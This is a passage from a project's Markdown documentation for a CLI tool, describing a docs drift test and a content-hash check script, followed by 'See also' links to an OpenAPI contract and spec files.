  drift test `internal/docgen/drift_test.go` (byte-compares each regenerated page
  against the committed tree, and fails LOUDLY when it cannot resolve the repo
  root or `site/` is absent) and `scripts/test-site-reference` (a content-hash
  comparison wired into `scripts/test verify`).

## See also

- `docs/api/v0.openapi.yaml` — the contract this CLI consumes.
- `docs/api/v0.md` — human-readable companion.
- `docs/MVP_SPEC.md` §5.1.4 — CLI component definition.
